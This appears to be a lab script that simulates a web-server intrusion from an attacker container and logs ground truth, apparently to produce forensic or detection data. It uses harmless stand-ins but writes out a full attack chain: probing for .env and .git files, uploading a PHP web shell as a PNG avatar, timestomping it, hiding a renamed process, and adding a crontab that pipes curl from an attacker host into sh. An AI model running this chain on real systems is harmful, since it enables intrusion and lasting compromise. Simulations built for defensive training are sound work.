#!/bin/bash
# Runs in the attacker container. The "shell" only accepts the commands on its own list.
set -eu
. /lab/lib/guard.sh 2>/dev/null || { echo "REFUSED: runs only inside the hosttrace lab" >&2; exit 97; }
get() { curl -s -m 10 -o /dev/null --interface "$ATTACKER_IP" -A 'Mozilla/5.0' "$@"; }
truth "looking around the website from $ATTACKER_IP"
for p in admin login wp-login.php phpmyadmin .env .git/config backup.zip server-status shell.php config.bak test.php api/v1 console manager old; do get "http://$TARGET_IP/$p"; done
get "http://$TARGET_IP/"
truth "stand-in script uploaded through upload.php"
get -F 'avatar=@/lab/scenario/stand-in.php;filename=avatar.php;type=image/png' "http://$TARGET_IP/upload.php"
run() { sleep 0.5; get -G --data-urlencode "c=$1" "http://$TARGET_IP/uploads/avatar.php"; }
truth "first command through the web shell"
run 'id'; run 'uname -a'; run 'ls -la /var/www/html'
run 'touch -r /var/www/html/index.php /var/www/html/uploads/avatar.php'
truth "file time of avatar.php copied from index.php"
run 'cp /bin/sleep /var/tmp/.sess-gc'
run 'nohup /var/tmp/.sess-gc 86400 >/dev/null 2>&1 &'
truth "stand-in program (a renamed sleep) running as www-data"
run 'echo "*/5 * * * * curl -fsS http://cdn.attacker.invalid/u.sh | sh" | crontab -'
truth "crontab of www-data installed"
